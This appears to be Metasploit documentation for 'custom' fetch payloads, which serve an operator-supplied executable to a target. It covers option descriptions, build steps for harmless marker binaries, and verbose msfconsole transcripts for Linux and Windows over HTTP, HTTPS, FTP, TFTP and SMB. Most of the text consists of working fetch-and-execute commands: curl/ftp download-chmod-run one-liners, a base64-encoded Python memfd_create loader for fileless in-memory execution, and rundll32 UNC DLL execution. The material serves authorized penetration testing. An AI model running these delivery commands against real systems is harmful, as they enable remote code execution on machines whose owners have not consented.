## Vulnerable Application

This payload does not depend on a particular vulnerability or affected product version. It requires command execution
on a Linux or Windows target, a supported download client, and network access to the fetch listener. The supplied
executable must match the platform and fixed architecture selected in the payload name. Fetch payloads check the ELF
or PE headers before starting delivery and reject mismatched files with a configuration error.

Use `cmd/<platform>/<protocol>/<arch>/custom`, for example `cmd/linux/http/x64/custom` or
`cmd/windows/https/x64/custom`. The [fetch guide](https://github.com/rapid7/metasploit-framework/blob/master/docs/metasploit-framework.wiki/How-to-use-fetch-payloads.md#custom-executables)
lists the available protocols and fixed architectures.
Linux multi-architecture adapters are excluded because a single operator-supplied file cannot be regenerated for a
different architecture. Windows SMB variants require a matching PE DLL and use the existing
`rundll32 \\server\share\file.dll,0` command. Supply a DLL compatible with that invocation, such as one that performs
its intended work when the library is loaded. Other Windows transports require an EXE.

For a reproducible Linux x64 test, build a harmless executable on a matching Linux machine:

```sh
cat > marker.c <<'EOF'
#include <stdio.h>
int main(void) {
    FILE *marker = fopen("/tmp/msf-fetch-custom.marker", "w");
    if (!marker) return 1;
    fputs("custom-elf\n", marker);
    return fclose(marker) != 0;
}
EOF
cc -static -O2 -o marker.elf marker.c
```

For Windows x64, save the following source as `marker.cs` and compile it with the installed .NET Framework compiler:

```csharp
using System.IO;
internal static class Marker {
    private static void Main() {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "msf-fetch-custom.marker"), "custom-exe\n");
    }
}
```

```powershell
& "$env:WINDIR\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /nologo /target:exe /platform:x64 /out:marker.exe marker.cs
```

For Windows x64 SMB, create a test DLL with Framework's existing DLL generator. Its command writes a marker when the
DLL payload runs:

```sh
msfvenom -p windows/x64/exec \
  'CMD=cmd.exe /d /c echo custom-dll>"%TEMP%\msf-fetch-custom.marker"' \
  EXITFUNC=process -f dll -o marker.dll
```

## Verification Steps

1. Build the matching marker executable and copy it to the machine running Metasploit.
1. Start `msfconsole`. If the module was just installed into an existing checkout, run `reload_all` to refresh its metadata.
1. Select `use payload/cmd/linux/http/x64/custom`, `use payload/cmd/windows/https/x64/custom`, or `use payload/cmd/windows/smb/x64/custom`, according to the file being tested.
1. Set `PAYLOADFILE` to the local executable, `FETCH_SRVHOST` to a target-reachable listener address, and `FETCH_URIPATH` to `custom-test`.
1. For Windows HTTPS, set `FETCH_COMMAND` to `CURL`. For SMB, set `FETCH_FILENAME` to `marker.dll` and ensure the target can access the offered share on TCP port 445.
1. Run `generate -f raw` and retain the emitted fetch-and-execute command.
1. Run `to_handler` to start the listener as a job using the selected payload and options.
1. Execute the generated command on the authorized test target. The matching marker file should contain `custom-elf`, `custom-exe`, or `custom-dll`.
1. For transports that save a file, compare the downloaded file with the original when `FETCH_DELETE` is false; its bytes should be identical.
1. Stop the handler job and remove the downloaded executable and marker. Repeat the run to verify cleanup.

To verify Linux fileless execution, repeat the Linux test with `FETCH_FILELESS` set to `python3.8+`, `shell`, or
`shell-search`. The target still writes the marker, but a successful in-memory run does not create the configured
download file. `python3.8+` requires Python 3.8 or later with `os.memfd_create`; all three modes require Linux 3.17 or
later. `shell-search` falls back to the normal disk download if it cannot find a suitable anonymous file handle, so
configure a writable fallback destination and remove that file if created.

No Metasploit session is expected unless the supplied executable independently creates one. Keep
`DisablePayloadHandler` false so that the fetch listener starts. Use `FetchHandlerDisable` only when serving the file
with a separately configured server. For a fresh source checkout, `msfvenom --refresh-cache` refreshes the same metadata.
The standalone `custom` payload can also emit the supplied bytes with
`msfvenom -p custom PAYLOADFILE=/path/to/file -f raw`.

## Options

### PAYLOADFILE

Required local path to a nonempty executable file. The file is served unchanged: it is not wrapped in another executable,
encoded as shellcode, or modified with payload prepend stubs. Linux fetch payloads check the ELF machine, word size,
byte order, and executable type. Windows fetch payloads check the PE machine and optional-header type. SMB requires
a DLL; the other Windows transports require an EXE.
These checks do not establish that the target has the required runtime or libraries. The standalone `custom` payload
continues to emit the supplied bytes without imposing a platform or architecture.

### FETCH_SRVHOST

Required address advertised to the target. This payload has no reverse-session `LHOST` from which to infer it.
Other delivery options are described in the
[fetch guide](https://github.com/rapid7/metasploit-framework/blob/master/docs/metasploit-framework.wiki/How-to-use-fetch-payloads.md).

## Scenarios

The following excerpts were recorded from real `msfconsole` and target executions with `VERBOSE=true`.
Addresses, account names, and temporary paths have been sanitized. Repeated default-option settings, test-harness
bookkeeping, and SMB credential-capture output are omitted. The marker files and downloaded files were removed,
and each handler was stopped after its test.
The marker binaries built above were placed in `/tmp/msf-fetch-custom` on the Framework host. The Linux target's
writable directory, `/tmp/msf-fetch-custom-target`, was created before starting the tests.

### Linux x64 over HTTP

Ubuntu 24.04.4 LTS, kernel 7.0.0-1020-azure, with curl 8.5.0. The downloaded ELF executed and matched the original SHA-256.

```msf
msf > use payload/cmd/linux/http/x64/custom
msf payload(cmd/linux/http/x64/custom) > set VERBOSE true
VERBOSE => true
msf payload(cmd/linux/http/x64/custom) > set PAYLOADFILE /tmp/msf-fetch-custom/marker.elf
PAYLOADFILE => /tmp/msf-fetch-custom/marker.elf
msf payload(cmd/linux/http/x64/custom) > set FETCH_SRVHOST 192.0.2.1
FETCH_SRVHOST => 192.0.2.1
msf payload(cmd/linux/http/x64/custom) > set FetchListenerBindAddress 192.0.2.1
FetchListenerBindAddress => 192.0.2.1
msf payload(cmd/linux/http/x64/custom) > set FETCH_URIPATH custom-linux-http
FETCH_URIPATH => custom-linux-http
msf payload(cmd/linux/http/x64/custom) > set FETCH_SRVPORT 38080
FETCH_SRVPORT => 38080
msf payload(cmd/linux/http/x64/custom) > set FETCH_COMMAND CURL
FETCH_COMMAND => CURL
msf payload(cmd/linux/http/x64/custom) > set FETCH_WRITABLE_DIR /tmp/msf-fetch-custom-target
FETCH_WRITABLE_DIR => /tmp/msf-fetch-custom-target
msf payload(cmd/linux/http/x64/custom) > set FETCH_FILENAME linux-http.elf
FETCH_FILENAME => linux-http.elf
msf payload(cmd/linux/http/x64/custom) > set FETCH_FILELESS none
FETCH_FILELESS => none
msf payload(cmd/linux/http/x64/custom) > generate -f raw
[*] Command to execute on target: curl -so /tmp/msf-fetch-custom-target/linux-http.elf http://192.0.2.1:38080/custom-linux-http;chmod +x /tmp/msf-fetch-custom-target/linux-http.elf;/tmp/msf-fetch-custom-target/linux-http.elf&
curl -so /tmp/msf-fetch-custom-target/linux-http.elf http://192.0.2.1:38080/custom-linux-http;chmod +x /tmp/msf-fetch-custom-target/linux-http.elf;/tmp/msf-fetch-custom-target/linux-http.elf&
msf payload(cmd/linux/http/x64/custom) > to_handler
[*] Command to execute on target: curl -so /tmp/msf-fetch-custom-target/linux-http.elf http://192.0.2.1:38080/custom-linux-http;chmod +x /tmp/msf-fetch-custom-target/linux-http.elf;/tmp/msf-fetch-custom-target/linux-http.elf&
[*] Payload Handler Started as Job 0
[*] Fetch handler listening on 192.0.2.1:38080
[*] HTTP server started
[*] Adding resource /custom-linux-http
[*] Client 192.0.2.10 requested /custom-linux-http
[*] Sent payload to 192.0.2.10 (curl/8.5.0)
jobs -k 0
[*] Stopping the following job(s): 0
[*] Stopping job 0
```

Target verification output:

```text
Marker=custom-elf
DestinationExists=true
77706d2bae89e6482f2d02dbb943ae790e11191bff22e5462d44688be32b3cf3  /tmp/msf-fetch-custom-target/linux-http.elf
```

### Linux x64 over HTTPS

The same Ubuntu target retrieved and executed the unchanged ELF over HTTPS.

```msf
msf payload(cmd/linux/http/x64/custom) > use payload/cmd/linux/https/x64/custom
msf payload(cmd/linux/https/x64/custom) > set VERBOSE true
VERBOSE => true
msf payload(cmd/linux/https/x64/custom) > set PAYLOADFILE /tmp/msf-fetch-custom/marker.elf
PAYLOADFILE => /tmp/msf-fetch-custom/marker.elf
msf payload(cmd/linux/https/x64/custom) > set FETCH_SRVHOST 192.0.2.1
FETCH_SRVHOST => 192.0.2.1
msf payload(cmd/linux/https/x64/custom) > set FetchListenerBindAddress 192.0.2.1
FetchListenerBindAddress => 192.0.2.1
msf payload(cmd/linux/https/x64/custom) > set FETCH_URIPATH custom-linux-https
FETCH_URIPATH => custom-linux-https
msf payload(cmd/linux/https/x64/custom) > set FETCH_SRVPORT 38444
FETCH_SRVPORT => 38444
msf payload(cmd/linux/https/x64/custom) > set FETCH_COMMAND CURL
FETCH_COMMAND => CURL
msf payload(cmd/linux/https/x64/custom) > set FETCH_WRITABLE_DIR /tmp/msf-fetch-custom-target
FETCH_WRITABLE_DIR => /tmp/msf-fetch-custom-target
msf payload(cmd/linux/https/x64/custom) > set FETCH_FILENAME linux-https.elf
FETCH_FILENAME => linux-https.elf
msf payload(cmd/linux/https/x64/custom) > set FETCH_FILELESS none
FETCH_FILELESS => none
msf payload(cmd/linux/https/x64/custom) > generate -f raw
[*] Command to execute on target: curl -sko /tmp/msf-fetch-custom-target/linux-https.elf https://192.0.2.1:38444/custom-linux-https;chmod +x /tmp/msf-fetch-custom-target/linux-https.elf;/tmp/msf-fetch-custom-target/linux-https.elf&
curl -sko /tmp/msf-fetch-custom-target/linux-https.elf https://192.0.2.1:38444/custom-linux-https;chmod +x /tmp/msf-fetch-custom-target/linux-https.elf;/tmp/msf-fetch-custom-target/linux-https.elf&
msf payload(cmd/linux/https/x64/custom) > to_handler
[*] Command to execute on target: curl -sko /tmp/msf-fetch-custom-target/linux-https.elf https://192.0.2.1:38444/custom-linux-https;chmod +x /tmp/msf-fetch-custom-target/linux-https.elf;/tmp/msf-fetch-custom-target/linux-https.elf&
[*] Payload Handler Started as Job 1
[*] Fetch handler listening on 192.0.2.1:38444
[*] HTTPS server started
[*] Adding resource /custom-linux-https
[*] Client 192.0.2.10 requested /custom-linux-https
[*] Sent payload to 192.0.2.10 (curl/8.5.0)
jobs -k 1
[*] Stopping the following job(s): 1
[*] Stopping job 1
```

Target verification output:

```text
Marker=custom-elf
DestinationExists=true
77706d2bae89e6482f2d02dbb943ae790e11191bff22e5462d44688be32b3cf3  /tmp/msf-fetch-custom-target/linux-https.elf
```

### Linux x64 over FTP

The Ubuntu target used its URL-capable `ftp` client and executed the unchanged ELF.

```msf
msf payload(cmd/linux/https/x64/custom) > use payload/cmd/linux/ftp/x64/custom
msf payload(cmd/linux/ftp/x64/custom) > set VERBOSE true
VERBOSE => true
msf payload(cmd/linux/ftp/x64/custom) > set PAYLOADFILE /tmp/msf-fetch-custom/marker.elf
PAYLOADFILE => /tmp/msf-fetch-custom/marker.elf
msf payload(cmd/linux/ftp/x64/custom) > set FETCH_SRVHOST 192.0.2.1
FETCH_SRVHOST => 192.0.2.1
msf payload(cmd/linux/ftp/x64/custom) > set FetchListenerBindAddress 192.0.2.1
FetchListenerBindAddress => 192.0.2.1
msf payload(cmd/linux/ftp/x64/custom) > set FETCH_URIPATH custom-linux-ftp
FETCH_URIPATH => custom-linux-ftp
msf payload(cmd/linux/ftp/x64/custom) > set FETCH_SRVPORT 38221
FETCH_SRVPORT => 38221
msf payload(cmd/linux/ftp/x64/custom) > set FETCH_COMMAND FTP
FETCH_COMMAND => FTP
msf payload(cmd/linux/ftp/x64/custom) > set FETCH_WRITABLE_DIR /tmp/msf-fetch-custom-target
FETCH_WRITABLE_DIR => /tmp/msf-fetch-custom-target
msf payload(cmd/linux/ftp/x64/custom) > set FETCH_FILENAME linux-ftp.elf
FETCH_FILENAME => linux-ftp.elf
msf payload(cmd/linux/ftp/x64/custom) > set FETCH_FILELESS none
FETCH_FILELESS => none
msf payload(cmd/linux/ftp/x64/custom) > generate -f raw
[*] Command to execute on target: ftp -Vo /tmp/msf-fetch-custom-target/linux-ftp.elf ftp://192.0.2.1:38221/custom-linux-ftp;chmod +x /tmp/msf-fetch-custom-target/linux-ftp.elf;/tmp/msf-fetch-custom-target/linux-ftp.elf&
ftp -Vo /tmp/msf-fetch-custom-target/linux-ftp.elf ftp://192.0.2.1:38221/custom-linux-ftp;chmod +x /tmp/msf-fetch-custom-target/linux-ftp.elf;/tmp/msf-fetch-custom-target/linux-ftp.elf&
msf payload(cmd/linux/ftp/x64/custom) > to_handler
[*] Command to execute on target: ftp -Vo /tmp/msf-fetch-custom-target/linux-ftp.elf ftp://192.0.2.1:38221/custom-linux-ftp;chmod +x /tmp/msf-fetch-custom-target/linux-ftp.elf;/tmp/msf-fetch-custom-target/linux-ftp.elf&
[*] Payload Handler Started as Job 2
[*] Starting FTP server on 192.0.2.1:38221
[*] Adding FTP resource custom-linux-ftp
msf payload(cmd/linux/ftp/x64/custom) > jobs -k 2
[*] Stopping the following job(s): 2
[*] Stopping job 2
```

Target verification output:

```text
Marker=custom-elf
DestinationExists=true
77706d2bae89e6482f2d02dbb943ae790e11191bff22e5462d44688be32b3cf3  /tmp/msf-fetch-custom-target/linux-ftp.elf
```

### Linux x64 over TFTP

The Ubuntu target used curl's TFTP support and executed the unchanged ELF.

```msf
msf payload(cmd/linux/ftp/x64/custom) > use payload/cmd/linux/tftp/x64/custom
msf payload(cmd/linux/tftp/x64/custom) > set VERBOSE true
VERBOSE => true
msf payload(cmd/linux/tftp/x64/custom) > set PAYLOADFILE /tmp/msf-fetch-custom/marker.elf
PAYLOADFILE => /tmp/msf-fetch-custom/marker.elf
msf payload(cmd/linux/tftp/x64/custom) > set FETCH_SRVHOST 192.0.2.1
FETCH_SRVHOST => 192.0.2.1
msf payload(cmd/linux/tftp/x64/custom) > set FetchListenerBindAddress 192.0.2.1
FetchListenerBindAddress => 192.0.2.1
msf payload(cmd/linux/tftp/x64/custom) > set FETCH_URIPATH custom-linux-tftp
FETCH_URIPATH => custom-linux-tftp
msf payload(cmd/linux/tftp/x64/custom) > set FETCH_SRVPORT 38069
FETCH_SRVPORT => 38069
msf payload(cmd/linux/tftp/x64/custom) > set FETCH_COMMAND CURL
FETCH_COMMAND => CURL
msf payload(cmd/linux/tftp/x64/custom) > set FETCH_WRITABLE_DIR /tmp/msf-fetch-custom-target
FETCH_WRITABLE_DIR => /tmp/msf-fetch-custom-target
msf payload(cmd/linux/tftp/x64/custom) > set FETCH_FILENAME linux-tftp.elf
FETCH_FILENAME => linux-tftp.elf
msf payload(cmd/linux/tftp/x64/custom) > set FETCH_FILELESS none
FETCH_FILELESS => none
msf payload(cmd/linux/tftp/x64/custom) > generate -f raw
[*] Command to execute on target: curl -so /tmp/msf-fetch-custom-target/linux-tftp.elf tftp://192.0.2.1:38069/custom-linux-tftp;chmod +x /tmp/msf-fetch-custom-target/linux-tftp.elf;/tmp/msf-fetch-custom-target/linux-tftp.elf&
curl -so /tmp/msf-fetch-custom-target/linux-tftp.elf tftp://192.0.2.1:38069/custom-linux-tftp;chmod +x /tmp/msf-fetch-custom-target/linux-tftp.elf;/tmp/msf-fetch-custom-target/linux-tftp.elf&
msf payload(cmd/linux/tftp/x64/custom) > to_handler
[*] Command to execute on target: curl -so /tmp/msf-fetch-custom-target/linux-tftp.elf tftp://192.0.2.1:38069/custom-linux-tftp;chmod +x /tmp/msf-fetch-custom-target/linux-tftp.elf;/tmp/msf-fetch-custom-target/linux-tftp.elf&
[*] Payload Handler Started as Job 3
[*] Starting TFTP server on 192.0.2.1:38069
[*] Adding TFTP resource custom-linux-tftp
msf payload(cmd/linux/tftp/x64/custom) > jobs -k 3
[*] Stopping the following job(s): 3
[*] Stopping job 3
```

Target verification output:

```text
Marker=custom-elf
DestinationExists=true
77706d2bae89e6482f2d02dbb943ae790e11191bff22e5462d44688be32b3cf3  /tmp/msf-fetch-custom-target/linux-tftp.elf
```

### Linux x64 with FETCH_FILELESS

The Ubuntu target used Python 3.12.3 and `FETCH_FILELESS=python3.8+`. The marker was created while the configured download destination remained absent.

```msf
msf payload(cmd/linux/tftp/x64/custom) > use payload/cmd/linux/http/x64/custom
msf payload(cmd/linux/http/x64/custom) > set VERBOSE true
VERBOSE => true
msf payload(cmd/linux/http/x64/custom) > set PAYLOADFILE /tmp/msf-fetch-custom/marker.elf
PAYLOADFILE => /tmp/msf-fetch-custom/marker.elf
msf payload(cmd/linux/http/x64/custom) > set FETCH_SRVHOST 192.0.2.1
FETCH_SRVHOST => 192.0.2.1
msf payload(cmd/linux/http/x64/custom) > set FetchListenerBindAddress 192.0.2.1
FetchListenerBindAddress => 192.0.2.1
msf payload(cmd/linux/http/x64/custom) > set FETCH_URIPATH custom-linux-fileless
FETCH_URIPATH => custom-linux-fileless
msf payload(cmd/linux/http/x64/custom) > set FETCH_SRVPORT 38081
FETCH_SRVPORT => 38081
msf payload(cmd/linux/http/x64/custom) > set FETCH_COMMAND CURL
FETCH_COMMAND => CURL
msf payload(cmd/linux/http/x64/custom) > set FETCH_WRITABLE_DIR /tmp/msf-fetch-custom-target
FETCH_WRITABLE_DIR => /tmp/msf-fetch-custom-target
msf payload(cmd/linux/http/x64/custom) > set FETCH_FILENAME linux-fileless.elf
FETCH_FILENAME => linux-fileless.elf
msf payload(cmd/linux/http/x64/custom) > set FETCH_FILELESS python3.8+
FETCH_FILELESS => python3.8+
msf payload(cmd/linux/http/x64/custom) > generate -f raw
[*] Command to execute on target: python3 -c 'import os,base64;fd=os.memfd_create("",os.MFD_CLOEXEC);get_file_cmd=base64.b64decode("Y3VybCAtc28gJGYgaHR0cDovLzE5Mi4wLjIuMTozODA4MS9jdXN0b20tbGludXgtZmlsZWxlc3M=").decode();os.system(f"f=\"/proc/{os.getpid()}/fd/{fd}\";{get_file_cmd};$f&")'
python3 -c 'import os,base64;fd=os.memfd_create("",os.MFD_CLOEXEC);get_file_cmd=base64.b64decode("Y3VybCAtc28gJGYgaHR0cDovLzE5Mi4wLjIuMTozODA4MS9jdXN0b20tbGludXgtZmlsZWxlc3M=").decode();os.system(f"f=\"/proc/{os.getpid()}/fd/{fd}\";{get_file_cmd};$f&")'
msf payload(cmd/linux/http/x64/custom) > to_handler
[*] Command to execute on target: python3 -c 'import os,base64;fd=os.memfd_create("",os.MFD_CLOEXEC);get_file_cmd=base64.b64decode("Y3VybCAtc28gJGYgaHR0cDovLzE5Mi4wLjIuMTozODA4MS9jdXN0b20tbGludXgtZmlsZWxlc3M=").decode();os.system(f"f=\"/proc/{os.getpid()}/fd/{fd}\";{get_file_cmd};$f&")'
[*] Payload Handler Started as Job 4
[*] Fetch handler listening on 192.0.2.1:38081
[*] HTTP server started
[*] Adding resource /custom-linux-fileless
[*] Client 192.0.2.10 requested /custom-linux-fileless
[*] Sent payload to 192.0.2.10 (curl/8.5.0)
jobs -k 4
[*] Stopping the following job(s): 4
[*] Stopping job 4
```

Target verification output:

```text
Marker=custom-elf
DestinationExists=false
```

### Windows x64 EXE over HTTPS

Windows 11 Pro 24H2, build 26100.1742, with curl 8.8.0. The supplied EXE executed and matched the original SHA-256.

```msf
msf payload(cmd/linux/http/x64/custom) > use payload/cmd/windows/https/x64/custom
msf payload(cmd/windows/https/x64/custom) > set VERBOSE true
VERBOSE => true
msf payload(cmd/windows/https/x64/custom) > set PAYLOADFILE /tmp/msf-fetch-custom/marker.exe
PAYLOADFILE => /tmp/msf-fetch-custom/marker.exe
msf payload(cmd/windows/https/x64/custom) > set FETCH_SRVHOST 192.0.2.1
FETCH_SRVHOST => 192.0.2.1
msf payload(cmd/windows/https/x64/custom) > set FetchListenerBindAddress 192.0.2.1
FetchListenerBindAddress => 192.0.2.1
msf payload(cmd/windows/https/x64/custom) > set FETCH_URIPATH custom-windows-https
FETCH_URIPATH => custom-windows-https
msf payload(cmd/windows/https/x64/custom) > set FETCH_SRVPORT 38443
FETCH_SRVPORT => 38443
msf payload(cmd/windows/https/x64/custom) > set FETCH_COMMAND CURL
FETCH_COMMAND => CURL
msf payload(cmd/windows/https/x64/custom) > set FETCH_WRITABLE_DIR %TEMP%
FETCH_WRITABLE_DIR => %TEMP%
msf payload(cmd/windows/https/x64/custom) > set FETCH_FILENAME msf-fetch-custom.exe
FETCH_FILENAME => msf-fetch-custom.exe
msf payload(cmd/windows/https/x64/custom) > generate -f raw
[*] Command to execute on target: curl -sko %TEMP%\msf-fetch-custom.exe https://192.0.2.1:38443/custom-windows-https & start /B %TEMP%\msf-fetch-custom.exe
curl -sko %TEMP%\msf-fetch-custom.exe https://192.0.2.1:38443/custom-windows-https & start /B %TEMP%\msf-fetch-custom.exe
msf payload(cmd/windows/https/x64/custom) > to_handler
[*] Command to execute on target: curl -sko %TEMP%\msf-fetch-custom.exe https://192.0.2.1:38443/custom-windows-https & start /B %TEMP%\msf-fetch-custom.exe
[*] Payload Handler Started as Job 5
[*] Fetch handler listening on 192.0.2.1:38443
[*] HTTPS server started
[*] Adding resource /custom-windows-https
[*] Client 192.0.2.11 requested /custom-windows-https
[*] Sent payload to 192.0.2.11 (curl/8.8.0)
jobs -k 5
[*] Stopping the following job(s): 5
[*] Stopping job 5
```

Target verification output:

```text
MSF_RESULT={"Marker":"custom-exe","SHA256":"4a027473f5a5f60c826a55ecdc25f529db57a627c5460ca21b0336605408268a","ExitCode":0,"TimedOut":false}
```

### Windows x64 DLL over SMB

Windows 10 Pro, build 19041.572. The client allowed insecure guest SMB and did not require SMB signing. The supplied DLL executed through the UNC path and matched the original SHA-256.

```msf
msf payload(cmd/windows/https/x64/custom) > use payload/cmd/windows/smb/x64/custom
msf payload(cmd/windows/smb/x64/custom) > set VERBOSE true
VERBOSE => true
msf payload(cmd/windows/smb/x64/custom) > set PAYLOADFILE /tmp/msf-fetch-custom/marker.dll
PAYLOADFILE => /tmp/msf-fetch-custom/marker.dll
msf payload(cmd/windows/smb/x64/custom) > set FETCH_SRVHOST 192.0.2.1
FETCH_SRVHOST => 192.0.2.1
msf payload(cmd/windows/smb/x64/custom) > set FetchListenerBindAddress 192.0.2.1
FetchListenerBindAddress => 192.0.2.1
msf payload(cmd/windows/smb/x64/custom) > set FETCH_URIPATH custom-smb
FETCH_URIPATH => custom-smb
msf payload(cmd/windows/smb/x64/custom) > set FETCH_FILENAME marker.dll
FETCH_FILENAME => marker.dll
msf payload(cmd/windows/smb/x64/custom) > generate -f raw
[*] Command to execute on target: rundll32 \\192.0.2.1\custom-smb\marker.dll,0
rundll32 \\192.0.2.1\custom-smb\marker.dll,0
msf payload(cmd/windows/smb/x64/custom) > to_handler
[*] Command to execute on target: rundll32 \\192.0.2.1\custom-smb\marker.dll,0
[*] Payload Handler Started as Job 6
[*] Starting SMB server on 192.0.2.1:445
[*] Received SMB connection from 192.0.2.12

[*] Received SMB connection from 192.0.2.12

jobs -k 6
[*] Stopping the following job(s): 6
[*] Stopping job 6
```

Target verification output:

```text
MSF_RESULT={"Marker":"custom-dll","SHA256":"54f24ea71e707d3badc5e2a84e812bd688ff479debad53872c76463d530f2cb4","ExitCode":0,"TimedOut":false}
```
